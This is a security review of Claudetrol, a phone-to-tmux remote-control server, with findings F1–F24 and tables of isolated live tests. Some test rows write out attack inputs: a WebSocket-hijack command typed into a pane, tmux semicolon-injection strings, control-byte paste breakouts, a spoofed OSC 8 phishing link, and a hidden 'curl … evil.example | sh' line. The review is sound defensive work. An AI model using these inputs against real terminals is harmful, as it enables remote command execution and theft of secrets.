# Claudetrol security review

- **Date:** 2026-12-04 (server review, F1–F13); 2026-12-05 (`web/` review, F14–F17; re-verification of F1–F17 against the fixes, and new findings F18–F21; in round 2, an independent review of B-front's round-1 `web/` changes, F22–F24)
- **Scope:**
  - Server review: `server/src/*.ts`, `hooks/claudetrol-hook.sh`, `scripts/install-hooks.ts`. Also read for context: `AGENTS.md`, `docs/PROTOCOL.md`, `shared/src/protocol.ts`, `server/src/types.ts`, `web/vite.config.ts`, `web/src/lib/ansi.ts`, `web/src/views/TerminalView.tsx`, `web/index.html`.
  - `web/` review: everything under `web/src`, plus `web/index.html`, `web/public/manifest.webmanifest`, `web/vite.config.ts` and the production build in `web/dist`.
- **Code state:** the server review used the working tree at 18:30 on 2026-12-04 (newest source change 18:14). The `web/` review used the tree at 06:30 on 2026-12-05, before any B-front change. Other groups were still editing, so line numbers may drift.
  - The re-verification (2026-12-05) used server files last changed at 06:28 (`hooks/claudetrol-hook.sh` 06:13, `scripts/install-hooks.ts` 06:25), and the `web/` tree with B-front's changes as of 07:10.
  - The round-2 independent review (§3.6) used commit `1d522bb`. Its links point at the working tree, where the cited lines hadn't moved.
  - The "Where" lines in each original finding point at the code as it was reviewed. The re-verification notes point at the fixed code.
- **Independence.** No agent was running B-front, so the reviewer took that role too, after the `web/` review. Any `web/` change made after 06:30 on 2026-12-05 was written by the reviewer, and someone else should review it. That includes F16's client half and the multi-line confirm for F9. In round 2, a separate reviewer agent did that review (§3.6, F22–F24).
- **Method:** a read-only code review, the existing test suite, and live tests against an isolated tmux server (`tmux -L ct-sec`) with a temporary `CLAUDETROL_CONFIG_DIR`. During the review:
  - no existing file was modified;
  - cloudflared was never launched;
  - the default tmux server, `~/.claude` and `~/.config/claudetrol` were never touched.
  - The re-verification used `tmux -L ct-rev`, port 7790, and temporary `CLAUDETROL_CONFIG_DIR`, `HOME` and `CLAUDETROL_SETTINGS_PATH` directories (§3.5).
  - The round-2 review used `tmux -L ct-rev2`, port 7791, and a temporary `CLAUDETROL_CONFIG_DIR` (§3.6).
- **Threat model.**
  - **Primary:** a remote attacker who knows the `*.trycloudflare.com` URL but not the token.
  - **Secondary (local):**
    - web pages served on other localhost ports;
    - other macOS users, containers and sandboxed apps on this Mac;
    - agents or tools that can write files in this repo.

## 1. Bottom line

> [!IMPORTANT]
> **After the fixes (re-verified 2026-12-05).** All thirteen server findings, F1–F13, are fixed. Every original live test that could be re-run now gives the safe result. The suite passes (15 files, 340 tests), and the typecheck is clean (§3.5).
>
> Still open:
> - **F18 (new, Low).** A program listening on another loopback port receives the browser's loopback `ct_auth` cookie. It can replay that cookie from a script with a forged Origin. F1's fix only stops the cookie being used inside the browser.
>   - This is now the only way to run commands without credentials.
>   - It needs a local attacker who can't read the config dir, such as another macOS user.
> - **F19 and F20 (new, Low).** Availability regressions introduced by the fixes:
>   - a server started as a background job stops at the first keystroke in its terminal;
>   - a history reply over 16 MiB drops a client that is reading normally.
> - **F14, F15 and F17 (`web/`).** Fixes are requested but not applied yet.
> - **F16.** The client half is done, and was reviewed independently in round 2 (§3.6). The server still doesn't clear a wrong cookie on 401.
> - **F21.** Small Info items from the re-verification.
> - **F22–F24 (new, round 2).** The independent review of F16's client half and F9's multi-line confirm (§3.6) found them correct against P3–P5: no stuck state, no leaked retry, no double send by the confirm, and nothing left behind after sign-out. It found:
>   - **F22 (Low):** after "Send N lines", the quick keys slide under the finger, so a double tap can type `3` or Ctrl-C into the pane;
>   - **F23 and F24 (Info):** accessibility, and smaller notes such as a held Ctrl+Enter passing the confirm.

**Original bottom line (2026-12-04, before the fixes).** I found no way past authentication for the remote attacker:
- The token is 256-bit and compared in constant time. The cookie was an HMAC of the token; since F6's fix it's a random per-login session.
- `/api/hook` refused tunnelled requests. Since F3's fix it's served only on a Unix socket.
- Static serving resists path traversal.
- tmux is driven through `execFile` argv with `--`.

Without the token, a remote attacker could only attack availability: CPU exhaustion (F4) and locking the phone out from a shared IP (F5).

The three Medium findings were local. Each one turned a smaller foothold into control of the terminals, or into reading every prompt:
- **F1:** any web page on any localhost port could drive every pane through the browser's loopback cookie. The fix was one line.
- **F2:** the installed Claude hook ran a file inside this repo. Anything that could write to the repo got code execution in every Claude session, with no prompt.
- **F3:** while Claudetrol wasn't running, the hook still sent every prompt, plus the hook secret, to whatever was listening on the port in a stale `runtime.json` (or on 7777).

**`web/` (added 2026-12-05).** I found no XSS:
- terminal output goes through ansi_up with HTML escaping;
- every other server-supplied string is rendered as React text;
- the built app runs under the CSP with no violations.

The four `web/` findings (F14–F17) are about whether the phone shows the truth:
- **F14:** a production `?mock=1` link shows fake permission prompts on the real origin.
- **F15:** terminal output can plant live links with fake text, or hide text from the phone.

Status is as of the re-verification on 2026-12-05. The "Where" column gives the lines at review time.

| # | Severity | Status | Finding | Where |
|---|---|---|---|---|
| F1 | Medium | Fixed | WebSocket origin check accepts any loopback origin on any port, so a local page can hijack the WebSocket and run commands | [ws.ts:69](../server/src/ws.ts#L69) |
| F2 | Medium | Fixed | The installed hook runs a script inside the writable repo | [install-hooks.ts:13](../scripts/install-hooks.ts#L13), [:129](../scripts/install-hooks.ts#L129), [:141](../scripts/install-hooks.ts#L141) |
| F3 | Medium (privacy) | Fixed | The hook sends every prompt and the hook secret to whatever owns the port in a stale `runtime.json` | [claudetrol-hook.sh:26-41](../hooks/claudetrol-hook.sh#L26-L41), [index.ts:94-102](../server/src/index.ts#L94-L102) |
| F4 | Low | Fixed | Unauthenticated requests can exhaust the CPU (rate-limiter prune is O(n) per failure; cookie hashing is uncapped) | [auth.ts:43-56](../server/src/auth.ts#L43-L56), [:64-69](../server/src/auth.ts#L64-L69), [:86-92](../server/src/auth.ts#L86-L92) |
| F5 | Low | Fixed | The rate limit is checked before credentials, so anyone sharing the phone's IP can lock it out | [ws.ts:247-248](../server/src/ws.ts#L247-L248), [http.ts:202-211](../server/src/http.ts#L202-L211) |
| F6 | Low | Fixed | The session cookie is static, works on any host and can't be revoked | [auth.ts:42](../server/src/auth.ts#L42), [:72](../server/src/auth.ts#L72) |
| F7 | Low | Fixed | The long-lived token is put in URLs and the QR code | [index.ts:115](../server/src/index.ts#L115), [:126-129](../server/src/index.ts#L126-L129) |
| F8 | Low | Fixed | tmux's parser eats a trailing `;` in input, a latent argument-injection risk | [tmux.ts:87](../server/src/tmux.ts#L87), [:92](../server/src/tmux.ts#L92) |
| F9 | Low | Fixed | Control characters and multi-line input are typed unfiltered | [actions.ts:78-89](../server/src/actions.ts#L78-L89) |
| F10 | Low | Fixed | No Host allow-list, so DNS rebinding reaches the unauthenticated endpoints | [http.ts:154-198](../server/src/http.ts#L154-L198), [ws.ts:233-251](../server/src/ws.ts#L233-L251) |
| F11 | Low | Fixed | Installer: non-atomic write, a lost-update race, and silent replacement of malformed entries | [install-hooks.ts:160](../scripts/install-hooks.ts#L160) |
| F12 | Info | Fixed | No CSP, and in this app an XSS means code execution | [http.ts:154-157](../server/src/http.ts#L154-L157), [TerminalView.tsx:18](../web/src/views/TerminalView.tsx#L18) |
| F13 | Info | Fixed | File modes, hook body read before the secret check, LAN bind, resource growth by authenticated clients | [config.ts](../server/src/config.ts), [http.ts:224-229](../server/src/http.ts#L224-L229) |
| F14 | Low | Open | `?mock=1` works in the production build, so a crafted link shows fake panes and fake permission prompts on the real origin | [main.tsx:40-47](../web/src/main.tsx#L40-L47) |
| F15 | Low | Open | OSC 8 links in terminal output become live links with spoofable text, and links with other schemes hide their text on the phone | [ansi.ts:82-89](../web/src/lib/ansi.ts#L82-L89), [TerminalView.tsx:16](../web/src/views/TerminalView.tsx#L16), [:64](../web/src/views/TerminalView.tsx#L64) |
| F16 | Low | Partly fixed | Signed-out handling: a dead cookie is retried every 5 s, there's no sign-out, and 4401 and 429 aren't handled | [store.ts:160-169](../web/src/data/store.ts#L160-L169), [transport.ts:48-49](../web/src/data/transport.ts#L48-L49) |
| F17 | Info | Open | Debug global, program-controlled pane titles, hard-wired proxy target, Vite dev-server CORS | [data/index.ts:28-30](../web/src/data/index.ts#L28-L30), [vite.config.ts:6](../web/vite.config.ts#L6) |
| F18 | Low | Open | A program listening on another loopback port can harvest the loopback cookie and replay it with a forged Origin (residual of F1) | [auth.ts:209](../server/src/auth.ts#L209), [ws.ts:273-281](../server/src/ws.ts#L273-L281), [index.ts:136](../server/src/index.ts#L136) |
| F19 | Low | Open | Regression from F7's fix: a server started as a background job stops at the first keystroke in its terminal | [index.ts:147-150](../server/src/index.ts#L147-L150) |
| F20 | Low | Open | Regression from F13's fix: one history reply over 16 MiB drops a client that is reading normally | [ws.ts:214-223](../server/src/ws.ts#L214-L223), [:347-351](../server/src/ws.ts#L347-L351) |
| F21 | Info | Open | Smaller items from the re-verification: SIGHUP cleanup, installer edge cases, link previews using up codes, no absolute session lifetime, and others | see [F21](#f21--smaller-items-from-the-re-verification) |
| F22 | Low | Open | After "Send N lines", the quick keys slide under the finger, so a double tap types `3` or Ctrl-C into the pane | [Composer.tsx:152](../web/src/controls/Composer.tsx#L152), [:202-229](../web/src/controls/Composer.tsx#L202-L229) |
| F23 | Info | Open | Accessibility: the rate-limit countdown is re-announced every second, focus falls to `body`, and the confirm buttons are 36 px tall | [ConnectionBanner.tsx:80](../web/src/controls/ConnectionBanner.tsx#L80), [:100-107](../web/src/controls/ConnectionBanner.tsx#L100-L107), [Dashboard.tsx:136-162](../web/src/views/Dashboard.tsx#L136-L162) |
| F24 | Info | Open (one item fixed) | Smaller notes from the independent review: a held Ctrl+Enter passes the confirm, a double tap sends an extra Enter, sign-out on iOS, and others | see [F24](#f24--smaller-notes-from-the-independent-review) |

## 2. Focus areas at a glance

| Focus area | Status | After the fixes (2026-12-05) | Verdict (2026-12-04) | Findings |
|---|---|---|---|---|
| Auth bypass: the `/auth` token flow, the cookie, timing-safe compares | Fixed | Random per-login sessions bound to the Host, with logout and idle expiry. Links carry one-time 10-minute codes, never the token. Small leftovers in F21. | No bypass: 256-bit token, constant-time compares, HMAC cookie. The weak spots are how long credentials live and where they get exposed. | F6, F7 |
| Rate-limit evasion via `cf-connecting-ip` / `x-forwarded-for` | Fixed | Valid credentials skip the limiter and wrong cookies count. The table is bounded, IPv6 is keyed by /64, and `cf-connecting-ip` is trusted only from loopback peers. | Can't be spoofed through Cloudflare, and XFF is ignored. IPv6 address rotation evades the per-IP limit, which doesn't matter for brute force. But the limiter is itself a DoS vector and a lockout tool. | F4, F5 |
| WebSocket origin and cookie checks, cross-site WebSocket hijacking | Partly fixed | The Origin must equal the Host, and the Host is allow-listed. But a program listening on another loopback port receives the loopback cookie and can replay it with a forged Origin (F18). | Remote origins are refused, but **any loopback origin on any port is accepted**. | F1, F10 |
| `/api/hook` reachable through the tunnel | Fixed | `/api/hook` is served only on a 0600 Unix socket, and over TCP it's 404. The hook never uses TCP. | Blocked: `cf-*` or XFF headers → 403, loopback peers only, and the secret is required. The hook *client* leaks to a stale port. | F3, F10 |
| Static file path traversal | No finding | Re-checked after the fixes (R24): nothing outside `web/dist` is served. | Not exploitable. | — |
| tmux argument injection (pane ids, key names, input text) | Fixed | A trailing `;` is escaped, pane ids and key names are strict, and control characters are stripped. | None today: argv only, `--` before text, allow-lists, known-pane check. tmux eats a trailing `;`, and control characters pass through. | F8, F9 |
| DoS: large messages, many subscriptions, slow clients | Partly fixed | Unauthenticated work is cheap and bounded, and queues and buffers are capped. Two regressions: a backgrounded server stops on a keystroke (F19), and a history reply over 16 MiB drops the client (F20). | Bounded for authenticated clients. Unauthenticated CPU use is the weak point. | F4, F13 |
| Secrets in logs, argv, the Referer header, `runtime.json` | Fixed | Only one-time codes are printed, and SIGINT and SIGTERM remove `runtime.json`. Single-line input still passes through tmux argv (F13, accepted). | The hook secret is not in argv, requests aren't logged, and `no-referrer` is set. The token is printed and sits in URLs, and `runtime.json` outlives the server. | F3, F7, F13 |
| Hook script injection, and the installer's edits to `settings.json` | Fixed | The hook runs a 0500 copy in the 0700 config dir, and the installer writes atomically. Two cosmetic edge cases remain (F21). | The script validates its inputs and the installer quotes the path correctly. The problems are where the script lives and the non-atomic write. | F2, F11 |
| `web/`: server- and terminal-derived strings in the DOM (title, cwd, command, event messages, ack errors, `document.title`, ANSI output with OSC 8 links) | Open | Unchanged; F15's fix isn't applied. | Only terminal output becomes HTML, through ansi_up with escaping; everything else is React text. No XSS. OSC 8 links are live, and can hide text. Pane titles are program-controlled. | F15, F17 |
| `web/`: `dangerouslySetInnerHTML` | Open | Unchanged (F15). | Two sinks, both fed by `renderAnsiLines` with `escape_html = true`. | F15 |
| `web/`: `?mock=1` and crafted links | Open | Unchanged (F14). The new `signedOut=1` and `limited=1` mock flags are reachable in production too. | The mock ships in the production build and runs from a link. Hash routes only select known panes. | F14 |
| `web/`: localStorage, sessionStorage, PWA and service-worker caching | Fixed | Still no web storage or service worker. Signing out, or being signed out, now clears panes, scrollback, drafts and toasts; round 2 confirmed it live (W22). | No web storage, no IndexedDB, no service worker. Drafts live in memory, but stay there after the session ends. | F16 |
| `web/`: Vite proxy config | Open | The dev proxy still works under F1's check (W12, W13). The dev server's CORS is unchanged (F17). | Keeps `Host` (no `changeOrigin`), so F1's strict check holds in dev. The target is hard-wired; the dev server's CORS lets other localhost ports read the app's source. | F17 |
| `web/`: sign-out, signed-out handling and the multi-line confirm (round 2) | Open | Correct against P3–P5, with no stuck state, leaked retry or double send (§3.6). A double tap after "Send N lines" can land on a quick key (F22). Accessibility and smaller notes in F23 and F24. | Not reviewed then: written on 2026-12-05. | F22, F23, F24 |

## 3. Method and evidence

### 3.1 Test suite

`cd server && npx vitest run`:
- **First run:** 223/224 passed. One e2e test failed: "sends multi-line input as one bracketed paste then submits" timed out waiting for a fresh message.
- **Second run (18:30):** 12 files, **234/234 passed**.

The failure looks flaky, or was caused by the concurrent edits. Keep an eye on it.

**Re-verification (2026-12-05):** 15 files, **340/340 passed**, including that e2e test. The run had `TMUX` unset, and a temporary `HOME`, config dir and settings path. `npm run typecheck` is clean for the server and for `web/`.

### 3.2 Live tests (isolated)

**Setup.**
- `tmux -L ct-sec`, with pane `%0` running `zsh -f` and pane `%1` running a byte logger.
- A temporary `CLAUDETROL_CONFIG_DIR`.
- The server on `127.0.0.1:47791` with `--socket ct-sec`.
- Cloudflare simulated by setting its headers by hand.

Everything was torn down afterwards.

**Versions:** tmux 3.7, Node v22.22.3, ws 8.23.1, Vite 8.4.1, ansi_up 6.0.6, macOS 27.0.

| ID | Test | Result |
|---|---|---|
| A0 | valid `/auth?token=` | 303 → `/`; `Set-Cookie: ct_auth=<64 hex>; Path=/; HttpOnly; SameSite=Lax; Max-Age=2592000` |
| A1 | 15 bad tokens, a new `cf-connecting-ip` each time | all 401, never 429 |
| A2 | bad tokens, the same `cf-connecting-ip` | 10 × 401, then 429 |
| A3 | bad tokens, `x-forwarded-for` rotated, no `cf-connecting-ip` | 10 × 401, then 429 (XFF is ignored for keying) |
| B1 / B2 | from a rate-limited IP: a valid-cookie upgrade; a valid-token `/auth` | 429; 429 |
| C1–C3 | 50 bad cookies on `/api/session`, 30 bad-cookie upgrades, then one bad `/auth` from the same IP | all 401, including that `/auth`, so cookie failures are never counted |
| D | valid cookie, Host `127.0.0.1:47791`, Origin `http://127.0.0.1:3000`, `http://localhost:8080` or `http://[::1]:1234` | 101 for all three; `http://evil.example` and `null` → 403 |
| D\* | through Origin `http://127.0.0.1:3000`: `input` `echo CSWSH_$((6*7))` with submit to `%0` | the pane printed `CSWSH_42` |
| E | Origin `https://evil.trycloudflare.com`, Host `victim.trycloudflare.com` | 403 (control with a matching origin → 101) |
| F | Host `rebind.attacker.example:47791` | `/healthz` 200, `/` 200; a same-origin upgrade with no cookie → 401 |
| G | `/api/hook`: with `cf-ray`; with XFF; no secret; wrong secret; valid secret; valid secret plus a rebinding Host | 403; 403; 403; 403; 204; 204 |
| H1 | input `ls;`, then input `;`, to the byte logger | received `ls`; then nothing |
| H2 | input `MARK\x0f\x1b[201~\x03\x04END` | received byte for byte |
| H3 | `echo CTRLO_$((6*7))\x0f` with `submit:false` into `zsh -f` | ran and printed `CTRLO_42` |
| H4 | pane `%0;run-shell`; key `-t` | "unknown pane"; "keys: invalid key: -t" |
| H5 | direct: `tmux -L ct-sec send-keys -l -- 'x;' display-message -p …` | the second tmux command ran |
| H6 | direct: a bracketed paste containing `ESC[201~` | tmux 3.7 rewrote it as a literal `^[[201~`, so no breakout |
| H7 | direct: `paste-buffer -p` of two lines into `/bin/bash --norc` (bash 3.2) | the first line ran without Enter |
| H8 | direct: the proposed F8 escape applied to `x;`, `;`, `a\;`, `find . -exec rm {} \;`, `no-semicolon` | all arrived unchanged; without the escape, `x;` → `x` and `{} \;` → `{} ;` |
| J | a 1.5 MiB WebSocket frame | connection closed with 1009 |
| K | SIGINT, then inspect the config dir | `runtime.json` still present, holding the dead pid |
| L | a rogue listener on the stale port; run the hook with a UserPromptSubmit body | the listener received the prompt, `transcript_path`, `cwd` and the 64-hex hook secret |
| M | the real Vite 8.4.1 proxy (no `changeOrigin`) in front of a stub | the backend saw `Host: localhost:5199` and `Origin: http://localhost:5199`, and the same for 127.0.0.1 |

D and D\* used a scripted client that sends the Origin and Cookie a same-site browser page would send. That browsers really do attach a loopback cookie across ports comes from RFC 6265 §8.5 and SameSite's port-blind definition of "same site", not from a browser run.

### 3.3 Benchmarks (read-only, no server)

`createAuth().recordFailure()` with distinct IPv6 addresses:

| Entries in the failures map | Cost per failed `/auth` |
|---|---|
| 1k | 0.035 ms |
| 5k | 0.128 ms |
| 10k | 0.254 ms |
| 20k | 0.638 ms |
| 30k | 1.212 ms (≈ 40 ns per entry) |

`createAuth().isAuthed(cookieHeader)`:

| Cookie header | Cost |
|---|---|
| one value (normal, 72 B) | 0.002 ms |
| ~219 full-length `ct_auth` values (16 KB) | 0.143 ms |
| ~1,600 `ct_auth=x` values (16 KB) | 1.051 ms |

### 3.4 `web/` tests (2026-12-05)

**Setup.**
- A scratch production build.
- Headless Chrome at 390×844 with touch emulation, driven over the DevTools protocol. The "claude-in-chrome" extension wasn't available to this agent.
- For live tests, the reviewer server on `127.0.0.1:7790` with `--socket ct-rev`, a temporary `CLAUDETROL_CONFIG_DIR` and a temporary `HOME`.
- Requests to `evil.example` were intercepted and answered inside the test browser, so nothing left the machine.

| ID | Test | Result |
|---|---|---|
| W1 | `npx vite build` into a scratch directory | The same asset hashes as `web/dist`, including `assets/mock-BsNKKAHj.js` (45 kB) |
| W2 | grep the built JS, CSS and HTML | No `eval`, `new Function`, `document.write` or external origins. `innerHTML` appears only inside React. No `url(` or `@import` in the CSS. `index.html` has one inline `<style>` and a module script loaded by `src` |
| W3 | a scratch copy of `dist` with the F12 policy as a `<meta http-equiv>`, then as a header; walk through the mock dashboard, the focus view, typing in the composer, and the signed-out screen | 0 violations, and the manifest and icons load. Two control probes, `eval('1')` and an injected inline `<script>`, were both blocked, so the policy was in force |
| W4 | the built app on the reviewer server, which sends A-harden's real CSP (P5) | connects, renders and takes input, with 0 violations |
| W5 | `renderAnsiLines` on three OSC 8 lines: an https link with spoofed text, a `javascript:` link, and a URL containing `"` | `<a href="https://evil.example/phish">https://github.com/anthropics/claude-code</a>`; the `javascript:` link was dropped together with its text; `"` became `&quot;` |
| W6 | print that https link in a ct-rev pane, then tap it on the dashboard card and in the focus view | card: the pane opens. Focus view: the app navigates to `https://evil.example/phish`, with no `Referer` header |
| W7 | print a `file://` link and an `x:` link in a ct-rev pane | `capture-pane -p` shows `A: notes.txt (file link)` and `B: $ curl -s https://evil.example/p \| sh # harmless`. The phone shows `A:  (file link)` and `B: $  # harmless` |
| W8 | set the title `FAKE TITLE: build ok` with OSC 0 from a pane | the card title shows it, as text |
| W9 | open `?mock=1` on the production build | the full mock dashboard, with Claude permission dialogs. The only marker is the thin MOCK strip |
| W10 | a scratch build with F14's one-line fix | no mock chunk, and no `installMock` in the output |
| W11 | grep `web/src` for storage, service workers, URL parameters and HTML sinks | none of localStorage, sessionStorage, IndexedDB, `document.cookie` or a service worker. Only `mock` is read from the URL. The only HTML sinks are [TerminalView.tsx:16](../web/src/views/TerminalView.tsx#L16) and [:64](../web/src/views/TerminalView.tsx#L64) |
| W12 | B-front dev-proxy check (`tmux -L ct-test`, server on `:7777`, `npm run dev:web` on `:5173`): open `http://localhost:5173/auth?token=…`, open pane `%0`, send `echo DEVPROXY_$((6*7))`; then the same on the built app at `http://127.0.0.1:7777` with `BUILT_42` into `%1` | dev: 303 → `/`, the app's `ws://localhost:5173/ws` → 101, three cards, `DEVPROXY_42` in the pane and mirrored back. Built: the same, under the server's real CSP header. 0 CSP violations and 0 console errors in both |
| W13 | the W12 dev session cookie, scripted: an upgrade on `ws://localhost:5173/ws` with Origin `http://localhost:8000`; with Origin `http://localhost:5173`; the same cookie on `ws://127.0.0.1:7777/ws` | 403 (F1 holds through the proxy); 101; 401 (the session is bound to `localhost:5173`) |
| W14 | Vite dev-server CORS, with `curl` and a script: Origins `http://localhost:8000`, `http://127.0.0.1:9999` and `http://evil.example` against `/src/main.tsx`, `/@fs/<repo>/…`, `/@fs/<temp config dir>/token` and the proxied `/api/session` and `/api/logout` | see [F17](#f17--smaller-web-notes) |
| W15 | `store-p3.mts`: the store driven by a fake transport. Cases: 401 at start; a 4401 close; a failed open followed by 200 or 429; the retry time while rate-limited; `signOut` (success, a race with a close, an error); the server unreachable while signed out | 27/27 |
| W16 | the mock at 390×844 (`?mock=1`, `&signedOut=1`, `&limited=1`): the lines note, the inline confirm, the double-tap guard, Cancel and Escape, editing disarms the confirm, the control-character note, Claude panes don't ask, the two-step Sign out, toasts, panes and the title count cleared, no polling, "Check again" makes exactly one check, the 4401 card, the rate-limit countdown, no JS dialogs, no console errors | 59/59. The first run found that editing the text back to the warned version re-armed the confirm; fixed |
| W17 | live on `ct-test` (server on `:7777`), through the dev proxy on `:5173` and on the built app: sign-in leaves no secret in the URL; after the confirm, bash 3.2 ran every line; the server dropped the Esc, as the note said; logout → 204, the socket closed and the cards cleared; no polling for 15 s; "Check again" → one 401; an out-of-band logout → 4401 → one check; a stale cookie → one check and no socket; 0 CSP violations | 23/23 in each mode. Testing also found a toast that stayed on the signed-out card; it was fixed, and both modes were re-run |
| W18 | W3's CSP check on the rebuilt `web/dist` | 0 violations |

### 3.5 Re-verification of the server fixes (2026-12-05)

The status of each finding is in §1. Each finding in §4 ends with a re-verification note.

**Setup.**
- `tmux -L ct-rev` with four panes: `zsh -f`; the byte logger, with bracketed paste turned on like Claude Code; `bash --norc` (bash 3.2); and a pane of dense colour output for the 16 MiB test.
- The server started as briefed: `npx tsx server/src/index.ts --socket ct-rev --port 7790`, with temporary `CLAUDETROL_CONFIG_DIR`, `HOME` and `CLAUDETROL_SETTINGS_PATH` directories under short `/tmp` paths.
- Cloudflare simulated by setting its headers by hand. cloudflared was never run.
- Node v22.22.3, tmux 3.7, ws 8.23.1.
- Everything was torn down afterwards. Tokens, codes, cookies and the hook secret were redacted from every log.

**The original live tests (§3.2), before and after.**

| ID | Before (2026-12-04) | After (2026-12-05) |
|---|---|---|
| A0 | 303 with the HMAC cookie, the same value on every login | 303 with a new random 64-hex cookie on every login, for `/auth?code=` and `/auth?token=` alike |
| A1 | all 401, never 429 | Unchanged, by design: each Cloudflare client IP has its own budget. A failure is now cheap (R37), and IPv6 is keyed by /64 (R1) |
| A2 / A3 | 10 × 401, then 429; XFF ignored | Unchanged |
| B1 / B2 | 429; 429 | 101; 303. From the same IP, `/api/session` → 200 and a valid code → 303 (B3) |
| C1–C3 | wrong cookies never counted | Counted: 401 × 10, then 429, on `/api/session` and on `/ws`, malformed values included. Requests with no `ct_auth` aren't counted (C4) |
| D | 101 for all three foreign loopback Origins | 403 for all three, and for a different loopback name, a missing Origin and `null` |
| D\* | the pane printed `CSWSH_42` | 403; nothing reached the pane |
| E | 403 | 421 first: without a tunnel, no trycloudflare Host is allowed. E′ repeats it on an allowed Host: a foreign Origin → 403, the matching Origin → 101 |
| F | `/healthz` 200, `/` 200 | 421 on every route and on the upgrade, with or without a cookie |
| G | 403 × 4; 204; 204 | Over TCP → 404, even with the secret (G-tcp). On the Unix socket the checks hold, and a wrong secret is refused before the body is read (G-socket) |
| H1 / H8 | `ls;` → `ls`; `;` → nothing | Intact |
| H2 | byte for byte | `MARK[201~END`: control characters stripped |
| H3 | ran and printed `CTRLO_42` | Doesn't run |
| H4 | refused | Still refused, plus forms like `Enter;` and `r:0.0`; pane ids must be `%N` |
| H5 | (direct tmux) the second command ran | Through the app, the text arrives literally |
| H6 | (direct tmux) no breakout | Not re-run: ESC is now stripped |
| H7 | bash 3.2 ran the first line without Enter | Unchanged, and accepted in P1. The composer now asks for a second Send |
| J | 1009 | 1009 |
| K | `runtime.json` left behind with the dead pid | SIGINT and SIGTERM (K′) remove it and the hook socket. SIGHUP doesn't (R27, F21) |
| L | the listener got the prompt, `transcript_path`, `cwd` and the hook secret | Nothing received, in 6 variants (L1) |
| M | the Vite proxy kept Host and Origin | Not re-run on `ct-rev`; W12 and W13 cover it |

**New tests.**

| Area | Tests | Result |
|---|---|---|
| Limiter and cookie cost | R1, R2, R37, R38 | IPv6 keyed by /64; a 4,000-character `cf-connecting-ip` is harmless; 0.0002–0.0005 ms per failure, flat up to 100k keys; 16 KB of cookies costs under 0.05 ms |
| Host allow-list | R3–R5, R15 | Loopback spellings allowed, everything else 421; 14 Hosts crafted to inject into the CSP → 421; with two Host headers the first decides; a missing Host → 421 or 400 |
| Sessions | R7–R14, R25, R26, R39 | Random per login. Logout → 204, and that session's sockets close with 4401 while others stay open. Bound to the Host: the wrong Host → 401, and it counts. Ended by a restart, `--rotate-token` and idle expiry |
| Codes, and no secrets echoed | R16–R22, R32, R33 | Single use, even with 10 parallel redemptions; at most 4 live; bad codes count. Neither the token nor the hook secret appears in the output or in `runtime.json`. No response or log echoes a request's token, code or cookie |
| Caps | R6, R35, R36 | At most 32 queued tasks per pane; a paused client is dropped and the server stays healthy. R35 → F20 |
| Modes, signals and stdin | R23, R27–R31, K′ | Old 0755 and 0644 files tightened to 0700 and 0600. SIGHUP skips cleanup (F21), and the next start recovers. A second server on the same port exits. A stdin from `/dev/null`, closed, or a pipe is fine |
| Background job | R34 | Stopped by SIGTTIN at the first keystroke → F19 |
| Static traversal | R24 | Nothing outside `web/dist` is served |
| Installer | I1–I14 | See the F2 and F11 notes; I13 and I14 → F21 |
| Hook transport | L1–L4, G-tcp, G-socket | See the F3 and F13 notes; L3 and L4 → F21 |
| Local cookie harvest | R40 | 5/5 steps succeeded → F18 |

The raw logs and scripts stay in the reviewer's scratch folder outside the repo, with secrets redacted.

### 3.6 Independent review of B-front's round-1 changes (2026-12-05, round 2)

Round 1's reviewer wrote F16's client half and F9's multi-line confirm while acting as B-front (see Independence). In round 2 a separate reviewer agent reviewed that diff: 13 files under `web/src`, namely `contracts.ts`, `controls/Composer.tsx`, `controls/ConnectionBanner.tsx`, `controls/controls.css`, `data/index.ts`, `data/store.ts`, `data/transport.ts`, `mock/index.ts`, `mock/server.ts`, `mock/socket.ts`, `views/Dashboard.css`, `views/Dashboard.tsx` and `views/FocusView.tsx`. It was checked against P3, P4 and P5, against F9, F16 and W15–W17, and against the real server.

**Setup.**
- The code at commit `1d522bb`, run from a copy outside the repo. Its build has the same asset hashes as `web/dist`.
- `tmux -L ct-rev2` with two `bash --norc` panes (bash 3.2.57), and the server on `127.0.0.1:7791` with `--socket ct-rev2` and a temporary `CLAUDETROL_CONFIG_DIR`.
- Headless Chrome at 390×844 with touch emulation and a temporary profile, driven over the DevTools protocol. To stand in for a tunnel, some runs delayed incoming WebSocket frames by 300 ms inside the page.

| ID | Test | Result |
|---|---|---|
| W19 | the multi-line confirm: three lines for the bash pane, Send, then "Send 3 lines"; double taps 120, 250 and 400 ms apart | Arming adds a 95 px confirm row and lifts the quick keys from y=679 to y=600. "Send 3 lines" is 105×36 and Cancel 71×36. The tap removes the row at once, and the keys drop back: the quick key `3` is under the button's centre from 55 to 182 ms. On localhost the ack wins the race, so each double tap sent one `input` → F22 |
| W19e | W19 with incoming frames delayed 300 ms; a double tap 150 ms apart on the centre of "Send 3 lines" | `input`, then `keys ["3"]`. The `3` stayed at the prompt and ran with the next command: `bash: 3sleep: command not found` → F22 |
| W19f | the same on the button's right edge, with the lines `sleep 3; echo G1`, `echo G2` and `echo G3` | `input`, then `keys ["C-c"]` 198 ms after the first tap. The pane printed `^C` and `G1`; `echo G2` and `echo G3` never ran → F22 |
| W20 | a double tap on Send with one line of text | No delay: `input`, then an extra `keys ["Enter"]`. With the 300 ms delay the second tap is ignored while the send is pending. Older than B-front's changes → F24 |
| W21 | Ctrl+Enter held for 1.2 s (35 keydowns, auto-repeat) on two lines | The first keydown armed the confirm, and a repeat 400 ms later confirmed it. Once the text had cleared, each repeat after an ack sent an Enter: one `input`, then 19 `keys ["Enter"]` → F24 |
| W22 | sign out: "Sign out", "Yes, sign out", "Check again"; then sign in from a second tab and tap "Check again" | `POST /api/logout` carried the page's Origin and the cookie → 204 with `ct_auth=; Max-Age=0`, and the socket closed with 4401. Panes, screens and scrollback emptied; the signed-out card is `role="alert"`; the cookie jar is empty; 0 requests in the next 15 s. "Check again" → one `GET /api/session` with no cookie → 401. After signing in again, without a reload: open, 2 panes, and the old draft is gone. Focus fell to `body` after Cancel, after signing out and after "Check again" → F23 |
| W23 | ten wrong cookies with `curl`, then "Check again" with a junk cookie | 10 × 401, then 429. The app shows the rate-limited card with a 59 s wait, and makes 0 requests during it. Afterwards one tap → one check → 401 → the signed-out card. The countdown changed the text inside the `role="alert"` card once a second (70 changes; the alert is assertive and atomic) → F23 |
